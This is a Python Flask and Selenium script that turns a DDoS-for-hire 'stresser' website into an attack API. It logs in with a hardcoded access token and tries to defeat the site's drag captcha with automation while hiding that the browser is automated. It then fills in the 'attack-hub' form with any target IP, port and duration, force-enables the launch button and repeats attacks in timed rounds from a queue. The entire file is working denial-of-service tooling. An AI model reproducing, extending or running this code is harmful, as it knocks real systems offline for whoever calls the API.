from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from selenium.webdriver.common.action_chains import ActionChains
from webdriver_manager.chrome import ChromeDriverManager
import time
import threading
import queue
import sys
import random
import base64
import io
from PIL import Image
import numpy as np

app = Flask(__name__)
task_queue = queue.Queue()

# ==================== CONFIGURATION ====================
BASE_URL = "https://satellitestress.st"
ACCESS_TOKEN = "ab6488e5e0fe2ef42f96b5a90c4fdd0d744372ea94b44ab5f954e45dfec4267a"  # Replace with your token
# ==================== END CONFIGURATION ====================

driver = None
wait = None

def setup_browser():
    """Setup Chrome browser"""
    chrome_options = Options()
    chrome_options.add_argument("--headless=new")  # Change to False for debugging
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1920,1080")
    chrome_options.add_argument("--disable-blink-features=AutomationControlled")
    chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    chrome_options.add_argument("--disable-gpu")
    
    service = Service(ChromeDriverManager().install())
    driver = webdriver.Chrome(service=service, options=chrome_options)
    return driver

def solve_drag_captcha():
    """Solve drag/sliding captcha"""
    print("[*] Solving drag captcha...")
    time.sleep(3)
    
    try:
        # Find the draggable element (slider/puzzle piece)
        drag_selectors = [
            "div[class*='slider']",
            "div[class*='drag']",
            "div[class*='captcha'] div[class*='btn']",
            "div[class*='geetest']",
            "span[class*='slide']",
            ".captcha-slider",
            ".drag-btn",
            "[class*='handle']",
            "[class*='slider-btn']",
            "div[role='slider']"
        ]
        
        slider = None
        for selector in drag_selectors:
            try:
                slider = driver.find_element(By.CSS_SELECTOR, selector)
                print(f"[+] Found slider: {selector}")
                break
            except:
                continue
        
        if not slider:
            # Try XPath
            xpath_selectors = [
                "//div[contains(@class, 'slider')]",
                "//div[contains(@class, 'drag')]",
                "//span[contains(@class, 'slide')]"
            ]
            for selector in xpath_selectors:
                try:
                    slider = driver.find_element(By.XPATH, selector)
                    print(f"[+] Found slider: {selector}")
                    break
                except:
                    continue
        
        if slider:
            # Get slider size and position
            slider_width = slider.size['width']
            print(f"[*] Slider width: {slider_width}px")
            
            # Try to find the gap/track width
            track_selectors = [
                "div[class*='track']",
                "div[class*='bg']",
                "div[class*='gap']",
                ".captcha-track",
                ".slider-track"
            ]
            
            track = None
            for selector in track_selectors:
                try:
                    track = driver.find_element(By.CSS_SELECTOR, selector)
                    track_width = track.size['width']
                    print(f"[*] Track width: {track_width}px")
                    break
                except:
                    continue
            
            # Calculate distance to drag (usually 80-95% of track)
            if track:
                distance = int(track_width * 0.85)
            else:
                distance = random.randint(250, 350)
            
            print(f"[*] Dragging {distance}px")
            
            # Perform drag with smooth movement
            action = ActionChains(driver)
            action.click_and_hold(slider)
            
            # Move in steps for more natural movement
            steps = 10
            step_distance = distance / steps
            for i in range(steps):
                action.move_by_offset(step_distance, 0)
                time.sleep(0.05)
            
            action.release().perform()
            print("[+] Slider dragged")
            time.sleep(2)
            
            # Check if captcha solved
            try:
                success_elements = driver.find_elements(By.XPATH, "//*[contains(text(), 'success') or contains(text(), 'verified')]")
                if success_elements:
                    print("[+] Captcha solved successfully!")
                    return True
            except:
                pass
            
            return True
        else:
            print("[!] No slider found")
            return True
            
    except Exception as e:
        print(f"[-] Drag captcha error: {e}")
        return False

def manual_captcha_solve():
    """Open visible browser for manual captcha solving"""
    global driver
    
    print("\n" + "="*60)
    print("⚠️ MANUAL CAPTCHA REQUIRED ⚠️")
    print("Opening browser window...")
    print("Please solve the drag captcha manually")
    print("="*60)
    
    # Close headless driver
    if driver:
        driver.quit()
    
    # Open visible browser
    chrome_options = Options()
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1280,720")
    
    service = Service(ChromeDriverManager().install())
    driver = webdriver.Chrome(service=service, options=chrome_options)
    
    driver.get(f"{BASE_URL}/auth")
    time.sleep(3)
    
    # Enter token
    token_input = driver.find_element(By.ID, "accessKey")
    token_input.send_keys(ACCESS_TOKEN)
    print("[+] Token entered")
    time.sleep(2)
    
    # Click login to trigger captcha
    login_btn = driver.find_element(By.ID, "loginSubmitBtn")
    login_btn.click()
    print("[+] Login clicked, captcha should appear")
    
    input("\nPress ENTER after you have solved the captcha and logged in...")
    
    return True

def init_session():
    """Initialize session with drag captcha handling"""
    global driver, wait
    print("[*] Initializing Session...")
    
    driver = setup_browser()
    wait = WebDriverWait(driver, 30)
    
    try:
        # Go to auth page
        print(f"[*] Loading {BASE_URL}/auth")
        driver.get(f"{BASE_URL}/auth")
        time.sleep(5)
        
        # Find and fill token
        token_input = wait.until(EC.presence_of_element_located((By.ID, "accessKey")))
        token_input.clear()
        token_input.send_keys(ACCESS_TOKEN)
        print("[+] Access token entered")
        time.sleep(2)
        
        # Click login to trigger captcha
        login_btn = driver.find_element(By.ID, "loginSubmitBtn")
        login_btn.click()
        print("[+] Login clicked, captcha should appear")
        time.sleep(5)
        
        # Try to solve drag captcha
        captcha_solved = solve_drag_captcha()
        
        if not captcha_solved:
            print("[!] Auto captcha failed, switching to manual mode")
            manual_captcha_solve()
        
        # Wait for redirect
        time.sleep(8)
        
        # Check if login successful
        current_url = driver.current_url
        print(f"[*] Current URL: {current_url}")
        
        if "dashboard" in current_url or "panel" in current_url:
            print("[+] Login successful!")
            return True
        else:
            driver.get(f"{BASE_URL}/dashboard")
            time.sleep(5)
            
            if "dashboard" in driver.current_url:
                print("[+] Dashboard loaded!")
                return True
            else:
                print("[-] Login failed!")
                return False
        
    except Exception as e:
        print(f"[-] Init Error: {e}")
        return False

def launch_attack(target_ip, target_port, duration):
    """Launch attack"""
    print(f"\n[→] Attacking {target_ip}:{target_port} for {duration}s")
    
    try:
        # Go to attack hub
        driver.get(f"{BASE_URL}/attack-hub")
        time.sleep(5)
        
        # Remove overlays
        try:
            driver.execute_script("""
                var overlays = document.querySelectorAll('.mud-overlay');
                overlays.forEach(el => el.remove());
            """)
        except:
            pass
        time.sleep(0.5)
        
        # Find and fill IP
        ip_input = wait.until(EC.presence_of_element_located((By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")))
        ip_input.clear()
        ip_input.send_keys(target_ip)
        print(f"[+] IP set: {target_ip}")
        time.sleep(1)
        
        # Find and fill port
        port_input = driver.find_element(By.CSS_SELECTOR, "input[type='number']")
        port_input.clear()
        port_input.send_keys(str(target_port))
        print(f"[+] Port set: {target_port}")
        time.sleep(1)
        
        # Set duration
        duration_inputs = driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
        if len(duration_inputs) > 1:
            duration_inputs[1].clear()
            duration_inputs[1].send_keys(str(duration))
            print(f"[+] Duration set: {duration}s")
        time.sleep(1)
        
        # Click launch
        launch_btn = driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
        driver.execute_script("arguments[0].removeAttribute('disabled');", launch_btn)
        time.sleep(0.5)
        driver.execute_script("arguments[0].click();", launch_btn)
        
        print(f"[✓] Attack launched!")
        return True
        
    except Exception as e:
        print(f"[-] Attack Error: {e}")
        return False

def worker():
    """Background worker"""
    while True:
        task = task_queue.get()
        if task is None:
            break
            
        target_ip, target_port, total_time = task
        
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK")
        print(f"Target: {target_ip}:{target_port}")
        print(f"Duration: {total_time} seconds")
        print("="*60)
        
        try:
            attack_duration = 30
            rounds = total_time // attack_duration
            remainder = total_time % attack_duration
            
            for round_num in range(rounds):
                if round_num > 0:
                    print(f"[*] Waiting 30 seconds...")
                    time.sleep(30)
                
                print(f"\n[*] Round {round_num + 1}/{rounds}")
                success = launch_attack(target_ip, target_port, attack_duration)
                
                if not success:
                    print(f"[-] Round {round_num + 1} failed!")
                    break
            
            if remainder > 0 and success:
                if rounds > 0:
                    time.sleep(30)
                print(f"\n[*] Final round: {remainder}s")
                launch_attack(target_ip, target_port, remainder)
            
            print(f"\n[✓] Attack completed!")
            
        except Exception as e:
            print(f"[-] Worker Error: {e}")
            
        task_queue.task_done()

@app.route('/api', methods=['GET'])
def api_handler():
    ip = request.args.get('ip')
    port = request.args.get('port')
    requested_time = request.args.get('time')
    
    if not ip or not port or not requested_time:
        return jsonify({"error": "Missing parameters. Use: ?ip=X&port=Y&time=Z"}), 400
    
    try:
        port = int(port)
        duration = int(requested_time)
    except ValueError:
        return jsonify({"error": "Port and Time must be numbers"}), 400
    
    task_queue.put((ip, port, duration))
    
    print(f"[+] Queued: {ip}:{port} for {duration}s")
    
    return jsonify({
        "status": "queued",
        "message": "Attack added to queue",
        "ip": ip,
        "port": port,
        "duration": duration,
        "queue_position": task_queue.qsize()
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "queue_size": task_queue.qsize()
    })

if __name__ == "__main__":
    print("="*60)
    print("SATELLITESTRESS API - DRAG CAPTCHA VERSION")
    print("="*60)
    print(f"Website: {BASE_URL}")
    print("="*60)
    
    if not init_session():
        print("[-] Failed to initialize")
        sys.exit(1)
    
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API READY on port 5001")
    print("\n📡 TEST:")
    print("   curl 'http://localhost:5001/api?ip=1.1.1.1&port=80&time=60'")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False, threaded=True)